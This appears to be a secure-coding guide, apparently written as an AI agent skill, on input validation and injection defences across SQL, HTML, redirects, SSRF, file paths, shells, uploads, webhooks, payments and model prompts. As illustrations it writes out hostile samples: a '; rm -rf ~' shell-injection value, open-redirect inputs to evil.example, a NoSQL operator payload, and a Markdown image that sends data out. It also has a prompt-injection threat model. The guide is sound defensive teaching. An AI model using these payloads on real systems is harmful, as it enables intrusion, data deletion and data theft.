# Input, output and injection

Every injection has the same shape: data from one party is placed into a string that another component reads as code or as a command. Validation at the boundary narrows what can arrive. Encoding or a structured interface at the sink is what stops the injection, because only the sink knows its own grammar. Do both.

Examples use web-standard APIs and Node's standard library; `db`, `json`, `store` and `session` are placeholders.

## Contents

- Validate at the boundary
- Size caps while reading
- Mass assignment and unexpected fields
- SQL and other query languages
- HTML output and XSS, by context
- Redirects
- Outbound requests (SSRF)
- File paths
- Processes and shells
- Deserialization and dynamic code
- File upload
- Webhooks and signature checks
- Payments
- Model prompts and prompt injection
- Sink table for an audit

## Validate at the boundary

- **Parse once, at the edge, into a typed value.** Handlers downstream receive the parsed object and never look at the raw request again. A second, slightly different parse deeper in is where the two disagree.
- **Allowlist.** State what is accepted (type, length, range, enum, format). A list of forbidden characters always misses one.
- **Reject, do not repair.** Stripping or rewriting bad input produces values nobody tested, and stripped fragments can join into the thing that was stripped.
- **Check every source**: body, query, path parameters, headers, cookies, uploaded file names, and fields inside stored JSON that came from a client earlier.
- **A failed parse is a 400 or 422, not a 500.** Catch the parser's exception; an unguarded `JSON.parse` on a request body turns bad input into server errors and noise in the alerts.
- Client-side validation is for the user's convenience. The server repeats all of it.

```ts
// A schema library gives the same result; this is the shape without one.
function parseNote(input: unknown): { title: string; day: string; mood: number | null } | null {
  const o = (input ?? {}) as Record<string, unknown>;
  if (typeof o.title !== 'string' || o.title.trim().length < 1 || o.title.length > 120) return null;
  if (typeof o.day !== 'string' || !/^\d{4}-\d{2}-\d{2}$/.test(o.day) || Number.isNaN(Date.parse(o.day))) return null;
  if (o.mood !== null && o.mood !== undefined && !(Number.isInteger(o.mood) && (o.mood as number) >= 1 && (o.mood as number) <= 5)) return null;
  return { title: o.title.trim(), day: o.day, mood: (o.mood as number | undefined) ?? null };   // named fields only
}
```

## Size caps while reading

A check such as `if (body.length > MAX)` after `await req.text()` runs when the whole body is already in memory. Refuse early on the declared length, and enforce the cap while reading, because the header can be absent or wrong.

```ts
async function readCapped(req: Request, max: number): Promise<Uint8Array | null> {
  if (Number(req.headers.get('Content-Length') ?? 0) > max) return null;
  if (!req.body) return new Uint8Array();
  const reader = req.body.getReader();
  const chunks: Uint8Array[] = [];
  let size = 0;
  for (;;) {
    const { done, value } = await reader.read();
    if (done) break;
    size += value.byteLength;
    if (size > max) { await reader.cancel(); return null; }      // stop reading, answer 413
    chunks.push(value);
  }
  const out = new Uint8Array(size);
  let at = 0;
  for (const c of chunks) { out.set(c, at); at += c.byteLength; }
  return out;
}
```

Also bound what is derived from input: array lengths, nesting depth, the number of rows one request can create, the page size a client may ask for, and regular expressions run on long input (a pattern with nested repetition can take exponential time).

## Mass assignment and unexpected fields

```ts
// Flaw: the caller adds "role": "admin" or "account_id": 7 to the body
await db.update('users', { ...req.body }, { id: session.userId });

// Fix: the write is built from named, parsed fields
const { displayName, locale } = parseProfile(body);
await db.run('UPDATE users SET display_name = ?, locale = ? WHERE id = ?', [displayName, locale, session.userId]);
```

The same applies to ORM `create(req.body)` and to GraphQL input types that expose more than the form does. When merging untrusted objects recursively, a key named `__proto__` or `constructor` can alter every object in the process; copy named fields, or use a schema that drops unknown keys.

## SQL and other query languages

The rule: bind every value, and choose identifiers (table, column, sort direction) from a fixed list in code. That holds for SQL, for NoSQL filters built from request objects (a body of `{"password": {"$ne": ""}}` is a query operator, so check that values are strings), and for search DSLs.

The statement shapes, the per-user scope in the WHERE clause and the inventory of SQL strings belong to the `db-craft` skill, in its data safety step. Use it for the SQL side.

## HTML output and XSS, by context

Where the value lands decides the encoding. One "sanitize" function for all places is wrong in most of them.

| Context | Safe way | Notes |
|---|---|---|
| Text inside an element | The framework's default interpolation, or `textContent` in DOM code | Escapes `& < > " '` |
| Attribute value | Framework binding or `setAttribute`, always quoted | An unquoted attribute ends at a space |
| URL attribute (`href`, `src`, `action`) | Parse, then allow only `http:`, `https:` and `mailto:` | `javascript:` survives HTML escaping untouched |
| Inside a script block | Do not interpolate. Put JSON in a `data-` attribute or a JSON script element and read it from code | If unavoidable: `JSON.stringify(v).replace(/</g, '\\u003c')` |
| Inside CSS, or an event-handler attribute | Do not put untrusted values there | No reliable escaping |
| Rich text or Markdown from users or a model | Render, then pass the HTML through an allowlist sanitizer library | Sanitize the output of the Markdown step, not its input |

```ts
const escapeHtml = (s: string) =>
  s.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]!);

function safeHref(raw: string): string | null {
  try {
    const u = new URL(raw, 'https://app.example.com');
    return ['http:', 'https:', 'mailto:'].includes(u.protocol) ? u.href : null;
  } catch { return null; }
}

// DOM code: build nodes, do not concatenate markup
const li = document.createElement('li');
li.textContent = comment.body;                         // not li.innerHTML = comment.body
```

- `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `dangerouslySetInnerHTML`, `v-html` and `{@html}` are the sinks to search for. Each is fine with a constant and a finding with anything a user, another system or a model wrote.
- Stored content is as untrusted as fresh input: a name saved last year is rendered today.
- User files served from the application's own origin run as the application. An uploaded SVG or HTML file is a script. See File upload.
- A content security policy is the second layer when an encoding is missed. Setting it up is in the `ship-safely` skill's security hardening reference.

## Redirects

A redirect target taken from the request (`?next=`, `?return=`) is an open redirect unless checked, and it lends your domain's name to a phishing link. Parse it against your own origin, accept only your own origins by exact match, and fall back to the home page:

```ts
const OWN_ORIGINS = new Set(['https://app.example.com']);
function safeReturn(raw: string | null): string {
  try {
    const u = new URL(raw ?? '/', 'https://app.example.com');
    return OWN_ORIGINS.has(u.origin) ? u.href : 'https://app.example.com/';
  } catch { return 'https://app.example.com/'; }
}
```

Compare `u.origin` with a set. A suffix test on the host accepts `evil-example.com`, and with a leading dot it still accepts every subdomain. Inputs that must all land on the home page: `https://evil.example/`, `//evil.example`, `/\evil.example`, `https://app.example.com@evil.example/`, `javascript:alert(1)`.

## Outbound requests (SSRF)

When the server fetches a URL that a user influences (webhook targets, import from URL, link previews, image proxies, a push subscription endpoint), the user is choosing where your server connects from inside your network.

Decide in this order:

1. **Fixed set of hosts known in advance?** Allowlist them by exact hostname (or a suffix that starts with a dot and belongs to the provider) and require `https:`. This is the strong form, and it is a few lines:

```ts
const PUSH_HOSTS = new Set(['fcm.googleapis.com', 'web.push.apple.com']);
function pushTarget(raw: unknown): string | null {
  if (typeof raw !== 'string' || raw.length > 1000) return null;
  try {
    const u = new URL(raw);
    return u.protocol === 'https:' && PUSH_HOSTS.has(u.hostname) ? u.href : null;
  } catch { return null; }
}
```

2. **Arbitrary hosts by design?** Then resolve the name, refuse loopback, link-local, private and other reserved ranges for IPv4 and IPv6, refuse redirects or re-check each hop, and know that checking and then fetching by name resolves twice. The resolver check with code and its remaining gap are in the `ship-safely` skill's security hardening reference; use that instead of writing one from memory.
3. Either way: a timeout, a response size cap, no credentials or internal headers forwarded, and do not return the raw response body or error text to the caller, since that turns a blind request into a reader for internal services.

## File paths

Best: user input never becomes a path. Store files under a generated id and keep the id-to-path mapping in the database. When a name from outside must select a file:

```ts
import { resolve, sep } from 'node:path';

function insideRoot(root: string, name: string): string {
  const base = resolve(root);
  const full = resolve(base, name);
  if (name.includes('\0') || !full.startsWith(base + sep)) throw new Error('path escapes the root');
  return full;
}
```

- Compare resolved paths. `..` segments, absolute paths and encoded separators all disappear in `resolve`; a test on the raw string does not catch them.
- `base + sep` matters: without the separator `/srv/files-private` passes a check for `/srv/files`.
- Symlinks inside the root can point outside it. Where users can create files there, resolve links first (`realpath`) and compare again.
- For deletes, moves and overwrites the bar is higher (the root itself must never be the target, and ownership must come from authenticated state). The `review-deep` skill's security checklist has that check.
- Archives: reject entries whose resolved path leaves the extraction folder, and cap the total uncompressed size and the entry count before extracting.

## Processes and shells

```ts
import { execFile } from 'node:child_process';

// Flaw: a shell parses the string, so `; rm -rf ~` in the name runs
exec(`git log --oneline -n 20 ${userPath}`);

// Fix: no shell, arguments as an array, and "--" so a leading dash is not an option
execFile('git', ['log', '--oneline', '-n', '20', '--', userPath], { timeout: 10_000 }, onDone);
```

- Avoid `exec`, `shell: true`, backticks and `system()` with anything that is not a constant. Escaping for a shell is not portable and not worth attempting.
- An argument array stops shell injection, not option injection. Put `--` before user-supplied positional arguments where the tool supports it, or reject values that begin with `-`.
- Pick the program from a fixed list, set a timeout, and do not pass the parent's whole environment when it holds secrets the child does not need.
- Prefer a library call to a process when one exists (an image library instead of a converter binary).

## Deserialization and dynamic code

- Untrusted data is parsed as JSON and then validated against a schema. Formats that can construct arbitrary objects or run code while loading (Python pickle, Java and PHP native serialization, YAML loaded with a full or "unsafe" loader) are for data you wrote yourself.
- `eval`, `new Function`, string arguments to `setTimeout`, dynamic `import()` or `require` with a path from input, and template engines compiling a template that a user supplied all execute input. Use a lookup table from allowed names to functions.
- XML parsers: turn off external entities and DTD processing unless the library does so by default, or a document can read local files and make requests.

## File upload

The declared content type and the extension are chosen by the sender. Decide what the file is by reading it.

```ts
const MAX_UPLOAD = 5 * 1024 * 1024;
const KINDS: [ext: string, mime: string, test: (b: Uint8Array) => boolean][] = [
  ['png', 'image/png', (b) => [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a].every((x, i) => b[i] === x)],
  ['jpg', 'image/jpeg', (b) => b[0] === 0xff && b[1] === 0xd8 && b[2] === 0xff],
  ['webp', 'image/webp', (b) => ascii(b, 0, 4) === 'RIFF' && ascii(b, 8, 12) === 'WEBP'],
  ['pdf', 'application/pdf', (b) => ascii(b, 0, 4) === '%PDF'],
];
const ascii = (b: Uint8Array, from: number, to: number) => String.fromCharCode(...b.slice(from, to));

const bytes = await readCapped(req, MAX_UPLOAD);
if (!bytes) return json({ error: 'too_large' }, 413);
const kind = KINDS.find(([, , test]) => test(bytes));
if (!kind) return json({ error: 'unsupported_type' }, 415);
const key = `${session.userId}/${crypto.randomUUID()}.${kind[0]}`;     // generated name; the client's name is metadata
await store.put(key, bytes, { contentType: kind[1] });
```

- **Cap the size while reading** (previous section), per file and per user in total.
- **Allowlist types by leading bytes.** Leading bytes show what a file claims to be, not that it is harmless, so the next rules still apply.
- **Generate the stored name.** The client's file name is display text: keep it in the database and encode it when shown.
- **Store outside anything that executes or is served as the app.** Object storage, or a folder the web server does not map.
- **Serve from a separate origin**, or with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`, with the content type you decided on. SVG and HTML are active content; exclude them unless they are sanitized and served isolated.
- **Check authorization on download** like any other object. An unguessable URL is a weak substitute.
- Images: cap pixel dimensions before decoding (a small file can expand to gigabytes), and re-encode where possible, which also drops embedded metadata such as location.

## Webhooks and signature checks

A webhook endpoint is public. The signature is its only authentication, so verify before parsing or acting.

```ts
async function verifiedEvent(req: Request, secret: string): Promise<unknown | null> {
  const raw = await readCapped(req, 256 * 1024);                 // the exact bytes that were signed
  const ts = req.headers.get('X-Hook-Timestamp') ?? '';
  const sig = req.headers.get('X-Hook-Signature') ?? '';
  if (!raw || !/^\d{1,12}$/.test(ts) || !/^[0-9a-f]{64}$/.test(sig)) return null;
  if (Math.abs(Date.now() / 1000 - Number(ts)) > 300) return null;                       // replay window
  const key = await crypto.subtle.importKey('raw', new TextEncoder().encode(secret), { name: 'HMAC', hash: 'SHA-256' }, false, ['verify']);
  const prefix = new TextEncoder().encode(`${ts}.`);
  const signed = new Uint8Array(prefix.length + raw.length);
  signed.set(prefix); signed.set(raw, prefix.length);
  const sigBytes = Uint8Array.from(sig.match(/../g)!, (h) => parseInt(h, 16));
  const ok = await crypto.subtle.verify('HMAC', key, sigBytes, signed);                  // the comparison happens inside the library
  return ok ? JSON.parse(new TextDecoder().decode(raw)) : null;
}
```

- **Header names, encoding and the signed string differ per provider.** Read the provider's documentation, and use the provider's SDK verification function when there is one.
- **Sign and verify the raw bytes.** Parsing the JSON and serialising it again changes whitespace and key order, and the signature no longer matches. Frameworks that parse the body before the handler need their raw-body option for this route.
- **Compare in constant time**: `crypto.subtle.verify`, or Node's `crypto.timingSafeEqual` on buffers of equal length (it throws on unequal lengths, so check the length first). `===` on signatures leaks how many leading characters matched.
- **Refuse stale timestamps** when the provider signs one, so a captured request cannot be replayed later.
- **Process each event id once.** Providers retry, and deliveries arrive out of order. Record the id with a unique constraint and ignore repeats.
- **Answer quickly, work later.** Acknowledge with a 2xx after verifying and storing; slow handlers cause retries.
- One secret per endpoint and per environment, kept with the other secrets and rotatable.
- An IP allowlist of the provider's addresses is an extra layer at most. Shared platforms and proxies make source addresses weak evidence.
- For webhooks you send: sign the same way, let customers rotate the secret, and treat the destination URL as an SSRF surface.

## Payments

- **The client never states the amount.** It sends product and quantity; the server looks up the price. A price, total or discount read from the request is editable by the buyer.
- **Fulfil on the verified webhook or a server-side status check**, not on the browser arriving at the success page. Anyone can open that URL.
- **Make fulfilment idempotent** on the payment or event id, since the webhook can arrive twice and before the redirect. Key design for retried writes is in the `api-contracts` skill.
- Use the provider's hosted fields or checkout so card numbers do not pass through your server. Do not log payment payloads.
- Check ownership on every order, invoice and refund id like any other object, and require a role for refunds.

## Model prompts and prompt injection

A model does not separate instructions from data. Any text in its context can steer it: the user's message, a document, a fetched page, a tool result, an earlier model reply, a file name. No prompt wording changes this, so the application decides what an injected instruction could achieve.

Draw the three capabilities before building. Injection becomes a data leak when all three are present in one context:

| Capability | Examples |
|---|---|
| Access to private data | Other users' rows, secrets, internal documents, tools that read them |
| Exposure to untrusted content | User text, uploads, web pages, mail, retrieved documents |
| A way to send data out | A fetch or mail tool, a link or image rendered from the output, a write that another party can read |

Remove at least one for every feature. Rules that follow:

- **Scope the context to the caller.** Put in only data this user may already see, selected by code with the session's user id. Then the worst outcome of an injection is the user misleading their own reply.
- **No secrets in prompts.** Assume the system prompt and everything else in context can be extracted.
- **Tools run with the caller's authority, enforced in the tool.** The user id comes from the session and is never an argument the model fills in. Validate every argument against a schema as you would a request body, and scope queries by owner.
- **Irreversible or outward actions need a person's confirmation**: sending, paying, deleting, publishing. Show what will be done in the application's own interface, not in model-written text.
- **Model output is untrusted input** to whatever receives it. Render it as text. If it is rendered as Markdown, sanitize the HTML and drop or proxy images and links to unknown hosts, because a rendered `![x](https://evil.example/?d=...)` sends data out without a click. Parse structured output against a schema and act only on an allowlisted set of actions; never pass it to a query, a shell, a path or `eval`.
- **Bound the cost.** Cap input length and output tokens, and give each account a quota taken atomically, because a model endpoint without one is a way to spend the owner's money. Cap tool-call loops.
- Marking untrusted text with delimiters and telling the model to treat it as data improves ordinary behaviour. Treat it as a quality measure and not as a boundary.
- Sending a user's personal data to a model vendor is sharing it with a third party; say so where the product's privacy text requires it, and send the minimum.
- Logs: record that a call happened, its size, duration and outcome. Do not write prompts or completions to general logs, since they contain the user's content.

```ts
// The tool closes over the session; the model supplies only what a user could
function toolsFor(session: Session) {
  return {
    async listInvoices(args: unknown) {
      const { status } = parseListArgs(args);                                  // schema, as for a request body
      return db.all('SELECT id, total, status FROM invoices WHERE account_id = ? AND status = ? LIMIT 50',
        [session.accountId, status]);                                          // owner from the session, not from args
    },
  };
}
```

## Sink table for an audit

For question 4 of the audit, and for judging a line the scan reported:

| Input reaches | Safe when | Finding when |
|---|---|---|
| SQL text | Values bound, identifiers from a fixed list | Request data concatenated or interpolated |
| HTML | Text node, framework interpolation, sanitized rich text | Markup built from stored, user or model text |
| URL attribute or redirect | Parsed, scheme and origin allowlisted | Used as given, or checked with a suffix or prefix test |
| Outbound request | Host from an exact allowlist, or resolved and range-checked | Host or whole URL from input |
| File path | Generated name, or resolved and contained in a root | Name from input joined to a folder |
| Process | Argument array, fixed program, `--` before values | A shell string, or input as the program or an option |
| Deserializer or `eval` | JSON then schema | Any object-constructing format or code evaluation |
| Model prompt | Caller's own data, no tools or caller-scoped tools, output as text | Other users' data or secrets in context, tools that act without a check, output rendered as markup |
| Log line | Ids, outcome, sizes | Credentials, request or response bodies, personal content |
